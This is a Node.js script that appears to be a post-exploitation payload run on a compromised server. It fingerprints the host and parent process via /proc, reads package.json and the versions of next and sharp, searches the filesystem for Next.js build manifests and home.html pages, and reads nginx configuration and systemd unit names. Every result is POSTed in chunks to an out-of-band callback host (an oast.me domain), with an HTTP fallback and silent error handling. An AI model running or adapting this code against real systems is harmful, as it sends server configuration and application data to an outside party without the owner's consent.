const fs = require('fs');
const cp = require('child_process');
const https = require('https');
const http = require('http');
const H = 'dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me';
function post(tag, body) {
  return new Promise(res => {
    try {
      const buf = Buffer.from(String(body));
      const opts = { hostname: H, port: 443, path: '/' + tag, method: 'POST', headers: { 'Content-Length': buf.length }, timeout: 8000 };
      const r = https.request(opts, resp => { resp.resume(); res(); });
      r.on('error', () => {
        try {
          const r2 = http.request({ hostname: H, port: 80, path: '/' + tag + '_h', method: 'POST', headers: { 'Content-Length': buf.length }, timeout: 8000 }, resp => { resp.resume(); res(); });
          r2.on('error', () => res());
          r2.on('timeout', () => { r2.destroy(); res(); });
          r2.end(buf);
        } catch (e) { res(); }
      });
      r.on('timeout', () => { r.destroy(); res(); });
      r.end(buf);
    } catch (e) { res(); }
  });
}
(async () => {
  const out = [];
  let ppid = process.ppid, pexe = '', pcwd = '';
  try { pexe = fs.realpathSync('/proc/' + ppid + '/exe'); } catch (e) {}
  try { pcwd = fs.realpathSync('/proc/' + ppid + '/cwd'); } catch (e) {}
  out.push('HELLO pid=' + process.pid + ' ppid=' + ppid + ' uid=' + process.getuid() + ' host=' + require('os').hostname() + ' arch=' + process.arch + ' nodeSelf=' + process.version);
  out.push('PEXE=' + pexe + ' PCWD=' + pcwd + ' CWD=' + process.cwd());
  try { out.push('PNODE=' + (pexe ? cp.execFileSync(pexe, ['-p', 'process.version'], {timeout: 5000}).toString().trim() : 'none')); } catch (e) { out.push('PNODE_ERR=' + String(e).slice(0, 100)); }
  await post('j_hello', out.join('\n'));

  const dirs = [...new Set([pcwd, pcwd + '/..', process.cwd(), '/app', '/srv/app', '/var/www/html', '/opt/app'])];
  for (const d of dirs) {
    try {
      const pj = JSON.parse(fs.readFileSync(d + '/package.json', 'utf8'));
      out.push('PKG ' + d + ' next=' + (pj.dependencies && pj.dependencies.next) + ' sharp=' + (pj.dependencies && pj.dependencies.sharp));
    } catch (e) {}
    try { out.push('SHARPJS ' + d + '=' + JSON.parse(fs.readFileSync(d + '/node_modules/sharp/package.json', 'utf8')).version); } catch (e) {}
    try {
      const s = require(d + '/node_modules/sharp');
      out.push('SHARPVER ' + d + '=' + JSON.stringify(s.versions) + ' conc=' + s.concurrency());
    } catch (e) {}
  }
  await post('j_ver', out.slice(-12).join('\n'));

  const hm = [];
  const seen = new Set();
  function walk(dir, depth) {
    if (depth > 4 || hm.length > 40) return;
    let ents; try { ents = fs.readdirSync(dir, { withFileTypes: true }); } catch (e) { return; }
    for (const e of ents) {
      if (e.name === 'node_modules' || e.name === 'proc' || e.name === 'sys' || e.name === 'dev') continue;
      if (e.name.startsWith('.')) continue;
      const p = dir + '/' + e.name;
      if (e.isDirectory()) {
        if (['/usr', '/lib', '/lib64', '/bin', '/sbin', '/var/lib', '/var/log'].includes(p)) continue;
        if (seen.has(p)) continue;
        seen.add(p);
        walk(p, depth + 1);
      } else if (['home.html', 'build-manifest.json', 'prerender-manifest.json', 'routes-manifest.json'].includes(e.name)) {
        hm.push(p);
      }
    }
  }
  for (const d of [...new Set([pcwd, process.cwd(), '/app', '/srv', '/var/www', '/opt', '/home', '/root', '/usr/src', '/workspace'])]) walk(d, 0);
  out.push('FOUND=' + JSON.stringify(hm));
  for (const f of hm.filter(x => x.endsWith('home.html')).slice(0, 4)) {
    try {
      const txt = fs.readFileSync(f, 'utf8');
      out.push('HOMEHTML ' + f + ' len=' + txt.length + ' head=' + txt.slice(0, 180).replace(/\s+/g, ' '));
    } catch (e) {}
  }
  for (const c of ['/etc/nginx/nginx.conf', '/etc/nginx/conf.d/default.conf', '/etc/nginx/conf.d/jcradio.conf']) {
    try { out.push('NGINX ' + c + ': ' + fs.readFileSync(c, 'utf8').slice(0, 900)); } catch (e) {}
  }
  try { out.push('SYS=' + fs.readdirSync('/etc/systemd/system').filter(x => /jcr|next|radio|node|pm2/i.test(x)).join(',')); } catch (e) {}
  // Split FOUND/NGINX into chunks <= 1800B so POST bodies never hit OAST limits
  let chunk = [];
  let clen = 0;
  for (const line of out) {
    if (clen + line.length > 1500) { await post('j_info', chunk.join('\n')); chunk = []; clen = 0; }
    chunk.push(line); clen += line.length + 1;
  }
  if (chunk.length) await post('j_info', chunk.join('\n'));
  process.exit(0);
})();
